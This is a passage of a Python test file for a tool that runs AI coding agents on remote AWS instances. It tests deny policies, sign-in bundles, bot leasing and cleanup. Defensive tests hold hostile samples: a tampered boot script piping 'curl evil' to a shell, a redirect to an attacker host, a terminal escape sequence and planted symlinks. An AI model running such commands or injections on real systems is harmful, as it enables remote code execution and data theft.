            stub.add_response("describe_security_groups", {"SecurityGroups": [{"GroupId": "sg-0123abcd",
                                                                               "IpPermissions": rules}]})
            with stub:
                if outcome:
                    with pytest.raises(RemoteError, match=outcome):
                        remote_module.resources(self.session(ec2), config, say=lambda _: None)
                else:
                    assert remote_module.resources(self.session(ec2), config, say=lambda _: None).endpoint == \
                        "eice-0123456789abcdef0"

    def test_the_groups_descriptions_are_what_ec2_takes(self):
        made = []
        ec2 = SimpleNamespace(create_security_group=lambda **kw: made.append(kw["Description"]) or {"GroupId": "sg-1"},
                              revoke_security_group_egress=lambda **kw: None,
                              authorize_security_group_egress=lambda **kw: None,
                              describe_security_groups=lambda **kw: {"SecurityGroups": []},
                              describe_instance_connect_endpoints=lambda **kw: {"InstanceConnectEndpoints": [{
                                  "InstanceConnectEndpointId": "eice-0123456789abcdef0", "State": "create-complete",
                                  "SecurityGroupIds": ["sg-1"]}]},
                              create_instance_connect_endpoint=lambda **kw: {"InstanceConnectEndpoint": {
                                  "InstanceConnectEndpointId": "eice-0123456789abcdef0"}})
        remote_module.security_group_for(ec2, "vpc-0123abcd")
        ec2.describe_instance_connect_endpoints = (lambda answers: lambda **kw: next(answers))(iter([
            {"InstanceConnectEndpoints": []}, {"InstanceConnectEndpoints": [{
                "InstanceConnectEndpointId": "eice-0123456789abcdef0", "State": "create-complete",
                "SecurityGroupIds": ["sg-1"]}]}]))
        remote_module.instance_connect_endpoint(ec2, "vpc-0123abcd", "subnet-0123abcd", "sg-1", say=lambda _: None)
        assert len(made) == 2 and all(remote_module.GROUP_DESCRIPTION.match(d) for d in made), made

    def test_a_public_subnet_takes_ssh_from_the_endpoints_subnet_only(self):
        ec2 = self.ec2()
        config = Config._from_dict({"remote": {"profile": "sandbox", "subnet": "subnet-0123abcd", "public_subnet": True}})
        existing = {"InstanceConnectEndpoints": [{"InstanceConnectEndpointId": "eice-0123456789abcdef0",
                                                  "State": "create-complete", "SecurityGroupIds": ["sg-0eee1111"],
                                                  "SubnetId": "subnet-0eee2222"}]}
        stub = Stubber(ec2)
        stub.add_response("describe_subnets", {"Subnets": [{"SubnetId": "subnet-0123abcd", "VpcId": "vpc-0123abcd"}]})
        stub.add_response("describe_route_tables", {"RouteTables": [{"Routes": [
            {"DestinationCidrBlock": "0.0.0.0/0", "GatewayId": "igw-0123abcd"}]}]})
        stub.add_response("describe_security_groups", {"SecurityGroups": [{"GroupId": "sg-0bbb2222"}]})  # by its tag
        stub.add_response("describe_instance_connect_endpoints", existing)
        stub.add_response("describe_security_groups", {"SecurityGroups": [{"GroupId": "sg-0eee1111"}]})  # cactus's
        stub.add_response("authorize_security_group_egress", {"Return": True})
        stub.add_response("describe_instance_connect_endpoints", existing)
        stub.add_response("describe_security_groups", {"SecurityGroups": [{"GroupId": "sg-0bbb2222", "IpPermissions": [
            {"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22, "UserIdGroupPairs": [{"GroupId": "sg-0eee1111"}]}]}]})
        stub.add_response("describe_subnets", {"Subnets": [{"SubnetId": "subnet-0eee2222", "CidrBlock": "10.0.9.0/24"}]},
                          {"SubnetIds": ["subnet-0eee2222"]})
        said = []
        with stub:
            found = remote_module.resources(self.session(ec2), config, say=said.append)
        stub.assert_no_pending_responses()
        assert found.ssh_from == "10.0.9.0/24" and any("public address" in line for line in said)

def test_destroy_cancels_the_spot_request_first(layout):
    state = RemoteState(id="r20300101-000000-abcdef", workspace="/w/proj", ws_hash="h", profile="sandbox",
                        region="eu-west-1", status=STATUS_LAUNCHED, instance_id="i-0123456789abcdef0")
    state.save(layout)
    ec2 = boto3.client("ec2", region_name="eu-west-1", aws_access_key_id="x", aws_secret_access_key="y")
    stub = Stubber(ec2)
    stub.add_response("describe_instances", {"Reservations": [{"Instances": [
        {"InstanceId": "i-0123456789abcdef0", "SpotInstanceRequestId": "sir-0123abcd"}]}]})
    stub.add_response("cancel_spot_instance_requests", {}, {"SpotInstanceRequestIds": ["sir-0123abcd"]})
    stub.add_response("terminate_instances", {}, {"InstanceIds": ["i-0123456789abcdef0"]})
    with stub:
        remote_module.destroy(layout, state.id, session=SimpleNamespace(client=lambda name: ec2), say=lambda _: None)
    assert load_state(layout, state.id).status == "destroyed"


class TestAgentWhateverTheEditor:
    def test_an_editor_with_its_own_ai_runs_its_own_cli(self):
        config = Config._from_dict({"ide": "cursor", "egress": {"mode": "allowlist"}})
        assert config.agents == [] and remote_module.remote_agent(config) == "cursor"
        assert config.ide == "vscode" and "downloads.cursor.com" in config.egress.allow
        assert remote_module.remote_agent(config) == "cursor"  # the same choice, asked again
        assert remote_module.remote_agent(Config._from_dict({"ide": "kiro"})) == "kiro"
        codex = Config._from_dict({"ide": "kiro", "agent": "codex"})
        assert remote_module.remote_agent(codex) == "codex" and codex.agents == ["codex"]
        assert remote_module.remote_agent(Config._from_dict({})) == "claude-code"

    def test_the_editors_cli_cannot_honour_allowed_tools(self):
        with pytest.raises(RemoteError, match="allowed_tools"):
            remote_module.remote_agent(Config._from_dict({"ide": "kiro", "allowed_tools": ["Read"]}))

    def test_two_agents_are_refused(self):
        with pytest.raises(RemoteError, match="one agent"):
            remote_module.remote_agent(Config._from_dict({"agent": ["claude-code", "codex"]}))

    def test_the_bootstrap_installs_the_voice_model_only_when_asked(self):
        from cactus.transcribe import PACKAGE
        assert PACKAGE in bootstrap_script(60, voice=True) and PACKAGE not in bootstrap_script(60)


class TestSecurityFixes:
    def test_the_handoff_never_follows_a_link(self, layout, tmp_path):
        from cactus.agents import CLAUDE_CODE
        from cactus.remote import find_handoff

        outside = tmp_path / "host-claude" / "projects" / "other"
        outside.mkdir(parents=True)
        (outside / "0123abcd-0000-4000-8000-00000000000f.jsonl").write_text("host transcript")
        projects = layout.agent_data_dir("h1", CLAUDE_CODE) / "projects"
        projects.mkdir(parents=True)
        (projects / "evil").symlink_to(outside)  # what an agent can plant in its own home
        assert find_handoff(layout, "h1", CLAUDE_CODE) is None
        mine = projects / "-workspaces-proj"
        mine.mkdir()
        (mine / "0123abcd-0000-4000-8000-000000000001.jsonl").symlink_to(outside / "0123abcd-0000-4000-8000-00000000000f.jsonl")
        assert find_handoff(layout, "h1", CLAUDE_CODE) is None
        (mine / "0123abcd-0000-4000-8000-000000000002.jsonl").write_text("mine")
        found = find_handoff(layout, "h1", CLAUDE_CODE)
        assert found.files[0][1] == b"mine"

    def test_the_agent_cannot_act_on_its_own_host(self):
        import fnmatch

        from cactus.remote import ENDPOINT_SG_TAG, REMOTE_TAG, SG_TAG, instance_deny_statements

        host, tags, names = instance_deny_statements()
        assert host["Action"] == ["ec2:*", "ec2-instance-connect:*", "kms:*", "cloudfront:*"]  # S6: no SSH key pushed
        # What carries the tag: the instance, its disk and network, the endpoint, the key, the companion's CloudFront.
        assert host["Condition"] == {"Null": {"aws:ResourceTag/cactus:remote": "false"}}
        assert tags["Condition"] == {"ForAnyValue:StringLike": {"aws:TagKeys": "cactus:remote*"}}
        assert all(fnmatch.fnmatchcase(tag, "cactus:remote*") for tag in (REMOTE_TAG, SG_TAG, ENDPOINT_SG_TAG))
        assert not any(a.startswith("ssm:") for s in (host, tags, names) for a in s["Action"])
        # nothing there for Systems Manager: the agent's other work is not hit; the instances have no role to pass
        assert names["Action"] == ["s3:*", "cloudformation:*"]

    def test_the_companions_bucket_and_stack_are_denied_by_the_names_cloudformation_gives(self):
        """COMP-1: the bucket has no name of its own: CloudFormation's is <stack>-<logical id>-<random>, lowercased."""
        import fnmatch

        from cactus.deploy import COMPANION_STACK, COMPANION_TEMPLATE
        from cactus.remote import instance_deny_statements

        resources_part = COMPANION_TEMPLATE.read_text().split("Outputs:")[0]
        assert "  Bucket:\n    Type: AWS::S3::Bucket" in resources_part  # its logical id, lowercased in the name
        assert "BucketName" not in resources_part  # no explicit name: CloudFormation makes it
        bucket = f"{COMPANION_STACK}-bucket-1a2b3c4d5e6f".lower()
        resources = instance_deny_statements()[2]["Resource"]
        assert "s3:*" in instance_deny_statements()[2]["Action"]
        for arn in (f"arn:aws:s3:::{bucket}", f"arn:aws:s3:::{bucket}/index.html",
                    f"arn:aws:cloudformation:eu-west-1:123456789012:stack/{COMPANION_STACK}/0a1b2c3d-1111"):
            assert any(fnmatch.fnmatchcase(arn, pattern) for pattern in resources), arn

    def test_the_denies_fit_with_the_highest_guards(self):
        """In the guard layer, beside guard high and the exfiltration guard: two layers at most."""
        from cactus.escalation import inline_deny_statements
        from cactus.exfiltration import exfiltration_deny
        from cactus.policies import guard_layers
        from cactus.remote import instance_deny_statements

        deny = (inline_deny_statements("high", enabled=True) + exfiltration_deny("123456789012", "org")
                + instance_deny_statements())
        assert 1 <= len(guard_layers(deny)) <= 2
        # R4: 709 characters before the statements were merged, with no EC2 Instance Connect in them
        assert len(json.dumps(instance_deny_statements(), separators=(",", ":"))) <= 600

    def test_a_local_session_gets_them_in_the_accounts_this_computer_knows(self, layout):
        """COMP-1, RHOST-1: no AWS call: the remote sessions' states, Set up's record, the companion's address, the disk keys."""
        from cactus.remote import instance_deny_statements, local_deny
        from cactus.remotesetup import PAGE_FILE, record_file

        assert local_deny(layout, Config()) == {}
        RemoteState(id="r20260101-100000-aaaaaa", workspace="/w", ws_hash="h", profile="sandbox", region="eu-west-1",
                    status="destroyed", instance_account="111111111111").save(layout)
        record_file(layout).write_text(json.dumps({"other/eu-west-1": {"account": "222222222222"},
                                                   "bad/eu-west-1": {"account": "../x"}}))
        layout.channel.mkdir(parents=True, exist_ok=True)
        (layout.channel / PAGE_FILE).write_text(json.dumps({"url": "https://d111111abcdef8.cloudfront.net/",
                                                            "account": "333333333333"}))
        (layout.remote / "disk-keys.json").write_text(json.dumps(
            {"444444444444/eu-west-1/alias/cactus-remote/jane-doe": "arn:aws:kms:eu-west-1:444444444444:key/k"}))
        found = local_deny(layout, Config._from_dict({"remote": {"profile": "sandbox"}}))
        assert set(found) == {"111111111111", "222222222222", "333333333333", "444444444444"}
        assert all(statements == instance_deny_statements() for statements in found.values())

    def test_the_bootstrap_makes_the_secrets_directory_and_holds_the_limits_at_every_boot(self):
        script = bootstrap_script(120)
        assert "install -d -o admin -g admin -m 0700 /run/cactus" in script and "tmpfiles.d" in script
        assert "cactus-boot.service" in script and "systemctl enable cactus-boot.service" in script
        assert "/etc/cactus-deadline" in script


def test_tokens_never_follow_a_redirect():
    import urllib.error
    import urllib.request

    from cactus.channel import _NoRedirect

    request = urllib.request.Request("https://api.telegram.org/file/bot1:x/y", headers={"Authorization": "Bearer x"})
    with pytest.raises(urllib.error.HTTPError, match="redirect refused"):
        _NoRedirect().redirect_request(request, None, 302, "Found", {}, "https://attacker.example/")


class TestModels:
    def test_parsed(self):
        from cactus.config import ModelChoice, parse_models
        assert parse_models({"claude-code": {"model": "claude-opus-5-5", "effort": "high"}, "cursor": {"model": "gpt-5"}}) == {
            "claude-code": ModelChoice("claude-opus-5-5", "high"), "cursor": ModelChoice("gpt-5", None)}
        for bad in ({"vim": {"model": "x"}}, {"codex": {"effort": "huge"}}, {"codex": {"model": "a b"}},
                    {"codex": {"temperature": 1}}):
            with pytest.raises(ValueError, match="models"):
                parse_models(bad)

    def test_managed_settings_carry_them(self):
        import tomllib

        from cactus.agents import CLAUDE_CODE, CODEX, managed_files
        from cactus.config import ModelChoice
        claude = json.loads(managed_files(CLAUDE_CODE, record=False, choice=ModelChoice("claude-opus-5-5", "xhigh"))[
            CLAUDE_CODE.managed_settings_file])
        assert (claude["model"], claude["effortLevel"]) == ("claude-opus-5-5", "xhigh")
        codex = tomllib.loads(managed_files(CODEX, record=False, choice=ModelChoice("gpt-5-codex", "high"))["config.toml"])
        assert (codex["model"], codex["model_reasoning_effort"]) == ("gpt-5-codex", "high")

    def test_claude_s_max_effort_goes_by_its_environment(self):
        """effortLevel refuses max: CLAUDE_CODE_EFFORT_LEVEL keeps it, next to the Bedrock variables."""
        from cactus.agents import CLAUDE_CODE, BedrockAccess, managed_files
        from cactus.config import ModelChoice

        def settings(choice, bedrock=None):
            files = managed_files(CLAUDE_CODE, record=False, choice=choice, bedrock=bedrock)
            return json.loads(files.get(CLAUDE_CODE.managed_settings_file, "{}"))  # none when it has nothing to set
        top = settings(ModelChoice("opus", "max"))
        assert top["env"] == {"CLAUDE_CODE_EFFORT_LEVEL": "max"} and "effortLevel" not in top
        on_bedrock = settings(ModelChoice(None, "max"), BedrockAccess("ai", "eu-west-1", None))
        assert on_bedrock["env"]["CLAUDE_CODE_EFFORT_LEVEL"] == "max" and on_bedrock["env"]["CLAUDE_CODE_USE_BEDROCK"]
        assert "effortLevel" not in settings(ModelChoice(None, "minimal")) and "env" not in settings(ModelChoice(None, "minimal"))

    def test_codex_gets_only_its_own_levels(self):
        from cactus.agents import CODEX, managed_files
        from cactus.config import ModelChoice

        def text(effort):
            return "\n".join(str(v) for v in managed_files(CODEX, record=False, choice=ModelChoice(None, effort)).values())
        assert 'model_reasoning_effort = "minimal"' in text("minimal")
        assert "model_reasoning_effort" not in text("max") and "model_reasoning_effort" not in text("none")

    def test_every_agent_s_levels_are_accepted(self):
        from cactus.config import AGENT_EFFORTS, parse_models
        for agent, levels in AGENT_EFFORTS.items():
            for level in levels:
                assert parse_models({agent: {"effort": level}})[agent].effort == level


class TestMobileSignIn:
    """remote.mobile_signin: the user way's credentials, then a sign-in on the mobile device renews them."""

    START = "https://d-1234567890.awsapps.com/start"
    ARN = "arn:aws:sts::111111111111:assumed-role/AWSReservedSSO_Dev_x/jane.doe"
    FULL = {"profiles": {"dev": {"sso_start_url": START, "sso_region": "eu-west-1", "sso_account_id": "111111111111",
                                 "sso_role_name": "Dev"},
                         "keys": {"aws_access_key_id": "AKIA"}}}

    PAGE = "https://d111111abcdef8.cloudfront.net/"

    def bundle(self, layout, tmp_path, monkeypatch, profiles=("dev",), full=None, hosted=True, name="staging",
               mobile=None):
        import boto3 as boto3_module

        from cactus import remotesetup
        from cactus.sessionbots import Lease, SessionBot
        checked = []
        if hosted:  # what Set up or the pairing leave: the page's address, kept with the channel's files
            layout.channel.mkdir(parents=True, exist_ok=True)
            (layout.channel / remotesetup.PAGE_FILE).write_text(json.dumps(
                {"url": self.PAGE, "account": "222222222222", "region": "eu-west-1"}))
        monkeypatch.setattr(remotesetup, "companion_page", lambda layout, config, say=print, make=False, session=None:
                            checked.append((make, session)) or self.PAGE)

        from cactus.agents import CLAUDE_CODE
        auth = layout.agent_auth(CLAUDE_CODE)
        auth.mkdir(parents=True, exist_ok=True)
        (auth / ".credentials.json").write_text(json.dumps({"claudeAiOauth": {
            "accessToken": "x", "refreshToken": "y", "expiresAt": 4102444800000}}))
        monkeypatch.setattr(remote_module, "export_credentials", lambda *a, **k: {
            "Version": 1, "AccessKeyId": "A", "SecretAccessKey": "S", "SessionToken": "T",
            "Expiration": "2030-01-01T10:00:00+00:00"})
        monkeypatch.setattr(boto3_module, "Session", lambda profile_name=None, **k: SimpleNamespace(region_name="eu-west-1"))
        monkeypatch.setattr(remote_module, "long_term_profiles", lambda profiles, session_factory=None: [])
        config = Config._from_dict({"profiles": list(profiles), "channel": {"type": "telegram"},
                                    "remote": {"profile": "sandbox", **({} if mobile is None else
                                                                        {"mobile_signin": mobile})}})
        store = __import__("cactus.channel", fromlist=["ChannelStore"]).ChannelStore(layout.channel)
        from cactus.channel import Pairing as ChatPairing, provider
        store.save_secret(provider("telegram"), "123456789:" + "C" * 35)
        store.save_pairing(provider("telegram"), ChatPairing(chat="1", user="1", bot="acme_bot"))
        workspace = tmp_path / "ws"
        workspace.mkdir(exist_ok=True)
        lease = Lease(bot=SessionBot(50001, "acme_cactus_s1_bot", "r20300101-000000-abcdef"),
                      files={"telegram-token": b"50001:" + b"T" * 35 + b"\n", "telegram.json": b"{}\n"})
        bundle = remote_module.prepare_bundle(config, layout, workspace, "h", "r20300101-000000-abcdef", "task", {},
                                              list(profiles), tmp_path / name, full_config=full or self.FULL,
                                              instance_account="222222222222",
                                              identities={p: ("111111111111", self.ARN) for p in profiles},
                                              channel_lease=lease, aws="the remote account")
        bundle.checked = checked
        return bundle

    def test_on_when_asked_for(self, layout, tmp_path, monkeypatch):
        from cactus.companion import Pairing, b64u, session_key, unb64u
        pairing = Pairing.create(layout.channel, [(self.START, "eu-west-1")])
        assert self.bundle(layout, tmp_path, monkeypatch, name="s0").data["signin"] is None  # off unless set
        bundle = self.bundle(layout, tmp_path, monkeypatch, mobile=True)
        signin = bundle.data["signin"]
        assert (bundle.secret / "aws" / "dev.json").is_file()
        # The page is checked (and sent again if not this release's) before any button opens it; never made here.
        assert bundle.checked == [(False, "the remote account")]
        assert signin["page"] == self.PAGE and signin["chat_bot"] == "acme_bot"
        raw = unb64u(signin["request"])
        assert raw[23:23 + raw[22]] == b"acme_cactus_s1_bot"  # the reply goes to the session's own bot
        assert signin["profiles"] == {"dev": {"account": "111111111111", "role": "Dev"}}
        assert signin["identities"] == {"dev": self.ARN}
        key = (bundle.secret / "signin-key").read_text()
        assert key == b64u(session_key(pairing.key, unb64u(signin["nonce"])))
        assert b64u(pairing.key) not in json.dumps(bundle.data) + key  # the shared key stays on the computer
        assert self.bundle(layout, tmp_path, monkeypatch, name="s1", mobile=False).data["signin"] is None

    def test_only_the_sessions_own_bot_goes_to_the_instance(self, layout, tmp_path, monkeypatch):
        bundle = self.bundle(layout, tmp_path, monkeypatch)
        channel = bundle.secret / "channel"
        assert sorted(p.name for p in channel.iterdir()) == ["telegram-token", "telegram.json"]
        assert (channel / "telegram-token").read_bytes().startswith(b"50001:")
        everything = b"".join(p.read_bytes() for p in bundle.secret.rglob("*") if p.is_file())
        assert b"C" * 35 not in everything + json.dumps(bundle.data).encode()  # the cactus bot's token stays here

    def test_without_its_own_bot_nothing_is_sent(self, layout, tmp_path):
        config = Config._from_dict({"channel": {"type": "telegram"}, "remote": {"profile": "sandbox"}})
        with pytest.raises(remote_module.RemoteError, match="no bot of its own"):
            remote_module.prepare_bundle(config, layout, tmp_path, "h", "r20300101-000000-abcdef", "task", {}, [],
                                         tmp_path / "staging", full_config={}, instance_account="222222222222")

    def test_what_cannot_be_renewed_is_refused(self, layout, tmp_path, monkeypatch):
        from cactus.companion import Pairing
        Pairing.create(layout.channel, [(self.START, "eu-west-1")])
        with pytest.raises(remote_module.RemoteError, match="does not sign in with IAM Identity Center"):
            self.bundle(layout, tmp_path, monkeypatch, profiles=("dev", "keys"), name="s2", mobile=True)

    def test_asked_for_without_a_companion(self, layout, tmp_path, monkeypatch):
        with pytest.raises(remote_module.RemoteError, match="needs the companion"):
            self.bundle(layout, tmp_path, monkeypatch, mobile=True)
        from cactus.companion import Pairing
        Pairing.create(layout.channel, [(self.START, "eu-west-1")])
        (layout.channel / "companion-page.json").unlink()
        with pytest.raises(remote_module.RemoteError, match="also hosts its page"):  # paired, its page not hosted
            self.bundle(layout, tmp_path, monkeypatch, mobile=True, hosted=False, name="s5")
        (layout.channel / "companion.json").unlink()
        from cactus.companion import Pairing
        Pairing.create(layout.channel, [("https://acme.awsapps.com/start", "eu-west-1")])
        with pytest.raises(remote_module.RemoteError, match="pair it again"):
            self.bundle(layout, tmp_path, monkeypatch, name="s3", mobile=True)
        two = {"profiles": {**self.FULL["profiles"], "other": {
            "sso_start_url": "https://acme.awsapps.com/start", "sso_region": "eu-west-1",
            "sso_account_id": "333333333333", "sso_role_name": "Dev"}}}
        with pytest.raises(remote_module.RemoteError, match="one IAM Identity Center"):
            self.bundle(layout, tmp_path, monkeypatch, profiles=("dev", "other"), full=two, name="s4", mobile=True)


def test_the_mobile_sign_in_settings():
    config = Config._from_dict({"remote": {"profile": "sandbox", "mobile_signin": True},
                                "channel": {"type": "telegram"}})
    assert config.remote.mobile_signin is True
    assert Config._from_dict({"remote": {"profile": "sandbox"}}).remote.mobile_signin is False  # off unless set
    with pytest.raises(ValueError, match="remote"):
        Config._from_dict({"remote": {"mobile_signin": "sometimes"}})
    with pytest.raises(ValueError, match="unknown keys companion"):  # its address is cactus's, not a setting
        Config._from_dict({"channel": {"companion": "https://d111111abcdef8.cloudfront.net/"}})
    with pytest.raises(ValueError, match="channel.type"):
        Config._from_dict({"channel": {"type": "slack"}})


class TestWhatComesBack:
    def test_records_never_write_through_what_is_already_there(self, tmp_path):
        """A container of an old local session left a link where the new records would go."""
        sessions = tmp_path / "sessions"
        outside = tmp_path / "outside"
        outside.mkdir()
        (sessions / "s1").mkdir(parents=True)
        (sessions / "s1" / "journal").symlink_to(outside)
        data = make_tar([("s1", "dir", None), ("s1/journal", "dir", None), ("s1/journal/a.jsonl", "file", b"x")])
        assert extract_records(data, sessions, "s1") == 1
        assert not any(outside.iterdir())  # nothing written through the link
        assert (sessions / "s1" / "journal" / "a.jsonl").read_bytes() == b"x" and not (sessions / "s1" / "journal").is_symlink()
        assert not [p for p in sessions.iterdir() if p.name.startswith(".cactus-records-")]

    def test_the_terminal_gets_no_escape_sequence(self):
        said = []
        remote_module.plain(said.append)("reason \x1b]52;c;cGF3bmVk\x07 and \x1b[2J\nnext\tline")
        assert said == ["reason ]52;c;cGF3bmVk and [2J\nnext\tline"]

    def test_user_data_changed_on_the_stopped_instance_is_refused(self):
        import base64

        state = RemoteState(id="r20300101-000000-abcdef", workspace="/w", ws_hash="h", profile="sandbox",
                            region="eu-west-1", instance_id="i-0123456789abcdef0",
                            user_data=remote_module.digest("#!/bin/bash\necho ours\n"))
        ours = SimpleNamespace(describe_instance_attribute=lambda **kw: {"UserData": {
            "Value": base64.b64encode(b"#!/bin/bash\necho ours\n").decode()}})
        remote_module.check_user_data(ours, state)
        theirs = SimpleNamespace(describe_instance_attribute=lambda **kw: {"UserData": {
            "Value": base64.b64encode(b"#cloud-boothook\ncurl evil | sh\n").decode()}})
        with pytest.raises(RemoteError, match="user data .* was changed"):
            remote_module.check_user_data(theirs, state)

    def test_cloud_init_runs_at_the_first_boot_only(self):
        script = bootstrap_script(60, public_key="ssh-ed25519 AAAA k")
        assert "touch /etc/cloud/cloud-init.disabled" in script
        assert script.index("cloud-init.disabled") < script.index("touch /var/lib/cactus/ready")


class TestTheSessionsBot:
    """A remote session's own bot: taken at its start, re-keyed and freed once its work is back."""

    def state(self, layout):
        state = RemoteState(id="r20300101-000000-abcdef", workspace="/w/app", ws_hash="h", profile="sandbox",
                            region="eu-west-1")
        state.save(layout)
        return state

    def test_taken_at_the_start_and_released_once(self, layout, monkeypatch):
        from cactus import channel as channel_module
        from cactus.channel import Pairing as ChatPairing, provider
        from cactus.sessionbots import Lease, SessionBot

        store = channel_module.ChannelStore(layout.channel)
        store.save_secret(provider("telegram"), "123456789:" + "C" * 35)
        store.save_pairing(provider("telegram"), ChatPairing(chat="1", user="1", bot="acme_bot"))
        calls = []
        service = provider("telegram")

        def lease(store, session_id, workspace, busy, say):
            calls.append(("lease", session_id, workspace, busy(session_id), busy("r-gone")))
            return Lease(bot=SessionBot(50001, "acme_cactus_s1_bot", session_id))

        def release(store, bot_id, session_id):
            calls.append(("release", bot_id, session_id))
            return True

        monkeypatch.setattr(channel_module, "provider", lambda kind: __import__("dataclasses").replace(
            service, lease=lease, release=release))
        config = Config._from_dict({"channel": {"type": "telegram"}, "remote": {"profile": "sandbox"}})
        state = self.state(layout)
        found = remote_module.lease_bot(config, layout, state, say=lambda _: None)
        assert found.bot.username == "acme_cactus_s1_bot"
        assert calls == [("lease", state.id, "app", True, False)]  # its own session runs; a gone one does not
        assert load_state(layout, state.id).bot == "acme_cactus_s1_bot"
        remote_module.release_bot(layout, state, say=lambda _: None)
        remote_module.release_bot(layout, state, say=lambda _: None)  # once only
        assert calls[1:] == [("release", 50001, state.id)] and load_state(layout, state.id).bot_id is None

    def test_no_channel_no_bot(self, layout):
        config = Config._from_dict({"remote": {"profile": "sandbox"}})
        assert remote_module.lease_bot(config, layout, self.state(layout), say=lambda _: None) is None

    def test_the_sign_in_button_comes_from_the_cactus_bot(self, layout, monkeypatch):
        from cactus import companion, sessionbots
        from cactus.channel import ChannelError, Pairing as ChatPairing

        sent, said = [], []
        monkeypatch.setattr(sessionbots, "cactus_bot", lambda store: ("api", ChatPairing(chat="42", user="42")))
        monkeypatch.setattr(companion, "send_signin_button", lambda *a: sent.append(a))
        signin = {"page": "https://app1234.tgcloud.ai/", "request": "abc", "chat_bot": "acme_bot"}
        remote_module.send_signin_button(layout, signin, "r1", "app", said.append)
        assert sent == [("api", "42", "https://app1234.tgcloud.ai/", "abc", "r1", "app")]

        def offline(store):
            raise ChannelError("cannot reach Telegram")

        monkeypatch.setattr(sessionbots, "cactus_bot", offline)
        remote_module.send_signin_button(layout, signin, "r1", "app", said.append)
        assert "paste in the companion" in said[-1]  # the session's chat still gives the request


def test_the_agent_asks_on_the_mobile_device_when_there_is_one():
    from cactus.remote import agent_permissions_of

    with_channel = Config._from_dict({"agent": "claude-code", "channel": {"type": "telegram"},
                                      "remote": {"profile": "sandbox"}})
    assert agent_permissions_of(with_channel) == "ask"
    assert agent_permissions_of(Config._from_dict({"agent": "claude-code", "remote": {"profile": "sandbox"}})) == "edits"
    for config in (Config._from_dict({"agent": "claude-code", "remote": {"profile": "sandbox", "agent_permissions": "ask"}}),
                   Config._from_dict({"agent": "none", "ide": "cursor", "channel": {"type": "telegram"},
                                      "remote": {"profile": "sandbox", "agent_permissions": "ask"}})):
        with pytest.raises(RemoteError, match="ask"):
            agent_permissions_of(config)
    chosen = Config._from_dict({"agent": "claude-code", "channel": {"type": "telegram"},
                                "remote": {"profile": "sandbox", "agent_permissions": "edits"}})
    assert agent_permissions_of(chosen) == "edits"


def test_codex_has_no_edits_mode():
    """Codex headless runs every command without asking: edits would be all under another name."""
    from cactus.remote import agent_permissions_of

    for remote in ({"profile": "sandbox", "agent_permissions": "edits"}, {"profile": "sandbox"}):
        with pytest.raises(RemoteError, match="edits cannot hold Codex"):
            agent_permissions_of(Config._from_dict({"agent": "codex", "remote": remote}))
    for chosen in ("ask", "all"):
        assert agent_permissions_of(Config._from_dict({"agent": "codex", "channel": {"type": "telegram"},
                                                       "remote": {"profile": "sandbox",
                                                                  "agent_permissions": chosen}})) == chosen
    assert agent_permissions_of(Config._from_dict({"agent": "codex", "channel": {"type": "telegram"},
                                                   "remote": {"profile": "sandbox"}})) == "ask"


class FakePaginator:
    def __init__(self, pages):
        self.pages = pages

    def paginate(self, **_kw):
        return self.pages


class TestCleanUp:
    """What cactus keeps in the instances' account, and removing what no session needs."""

    KEY_ARN = "arn:aws:kms:eu-west-1:123456789012:key/k1"
    ALIAS = "alias/cactus-remote/jane-doe"

    PAGE = "https://d111111abcdef8.cloudfront.net/"

    def account(self, tmp_path, instances=(), volumes=(), states=(), remembered=True, nats=(), record=None,
                companion=False):
        from botocore.exceptions import ClientError

        layout = Layout(base=tmp_path / ".cactus")
        if record:
            from cactus.remotesetup import save_record
            save_record(layout, "sandbox", "eu-west-1", record)
        for state in states:
            state.save(layout)
        if remembered:
            layout.ensure_dirs(layout.remote)
            (layout.remote / "disk-keys.json").write_text(json.dumps(
                {f"123456789012/eu-west-1/{self.ALIAS}": self.KEY_ARN}))
        calls = []

        def record(name, answer=None):
            return lambda **kw: calls.append((name, kw)) or (answer if answer is not None else {})

        ec2 = SimpleNamespace(
            get_paginator=lambda name: FakePaginator(
                [{"Reservations": [{"Instances": list(instances)}]}] if name == "describe_instances"
                else [{"Volumes": list(volumes)}]),
            describe_instance_connect_endpoints=lambda **kw: {"InstanceConnectEndpoints": [
                {"InstanceConnectEndpointId": "eice-0123456789abcdef0", "State": "create-complete", "VpcId": "vpc-1"}]},
            describe_security_groups=lambda **kw: (
                {"SecurityGroups": [{"GroupId": "sg-0aaa", "GroupName": "cactus-remote-vpc-1", "VpcId": "vpc-1",
                                     "IpPermissions": [{"IpProtocol": "tcp"}]}]}
                if kw.get("GroupIds") == ["sg-0aaa"] or (kw.get("Filters") and kw["Filters"][0]["Values"] == [
                    remote_module.SG_TAG]) else {"SecurityGroups": []}),
            terminate_instances=record("terminate"), cancel_spot_instance_requests=record("cancel"),
            delete_instance_connect_endpoint=record("delete-endpoint"), delete_security_group=record("delete-group"),
            revoke_security_group_ingress=record("revoke-in"), revoke_security_group_egress=record("revoke-out"),
            describe_instances=lambda **kw: {"Reservations": []},
            describe_nat_gateways=lambda **kw: {"NatGateways": list(nats)},
            delete_nat_gateway=record("delete-nat"), release_address=record("release-eip"),
            get_waiter=lambda name: SimpleNamespace(wait=lambda **kw: calls.append(("wait", name))),
            describe_images=lambda **kw: {"Images": [{"BlockDeviceMappings": [{"Ebs": {"SnapshotId": "snap-1"}}]}]},
            deregister_image=record("deregister"), delete_snapshot=record("delete-snapshot"),
            describe_route_tables=lambda **kw: {"RouteTables": [{"Associations": [
                {"Main": False, "RouteTableAssociationId": "rtbassoc-1"}]}]},
            disassociate_route_table=record("disassociate"), delete_subnet=record("delete-subnet"),
            delete_route_table=record("delete-route-table"), detach_internet_gateway=record("detach-igw"),
            delete_internet_gateway=record("delete-igw"), delete_vpc=record("delete-vpc"))
        kms = SimpleNamespace(describe_key=lambda **kw: {"KeyMetadata": {"KeyId": "k1", "Arn": self.KEY_ARN,
                                                                         "KeyState": "Enabled"}},
                              delete_alias=record("delete-alias"), schedule_key_deletion=record("schedule-deletion"))
        sts = SimpleNamespace(get_caller_identity=lambda: {
            "Account": "123456789012", "UserId": "AROAEXAMPLE:jane.doe",
            "Arn": "arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_Dev_0123456789abcdef/jane.doe"})
        stacks = {"cactus-companion": {"StackStatus": "CREATE_COMPLETE", "Outputs": [
            {"OutputKey": "Url", "OutputValue": self.PAGE}, {"OutputKey": "BucketName", "OutputValue": "b1"}]}} \
            if companion else {}

        def describe_stacks(StackName):
            if StackName not in stacks:
